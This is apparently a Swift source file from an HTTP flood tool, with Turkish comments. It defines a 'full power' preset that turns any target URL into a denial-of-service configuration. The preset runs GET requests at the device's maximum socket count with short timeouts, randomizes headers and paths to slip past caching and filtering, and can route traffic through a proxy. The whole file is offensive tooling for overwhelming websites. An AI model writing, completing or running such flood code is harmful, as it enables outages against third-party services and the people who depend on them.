import Foundation

enum AutoPreset {
    /// iPhone 11 için gerçek tam güç konfigürasyonu.
    static func fullPower(for url: URL,
                          duration: TimeInterval = 60,
                          proxy: ProxyConfig? = nil) -> NWFloodConfig? {
        guard let host = url.host, !host.isEmpty else { return nil }
        let useTLS = (url.scheme?.lowercased() == "https")
        let defaultPort: Int = useTLS ? 443 : 80
        let port = UInt16(clamping: url.port ?? defaultPort)
        let path: String = {
            let p = url.path.isEmpty ? "/" : url.path
            if let q = url.query, !q.isEmpty { return "\(p)?\(q)" }
            return p
        }()

        return NWFloodConfig(
            host: host,
            port: port,
            useTLS: useTLS,
            method: "GET",
            path: path,
            hostHeader: host,
            headers: [:],
            body: nil,
            concurrency: DeviceCapability.maxNWSockets,
            duration: duration,
            timeout: 3, // 8 yerine 3s (Hız için)
            randomizeHeaders: true,
            randomizePath: true,
            proxy: proxy
        )
    }
}
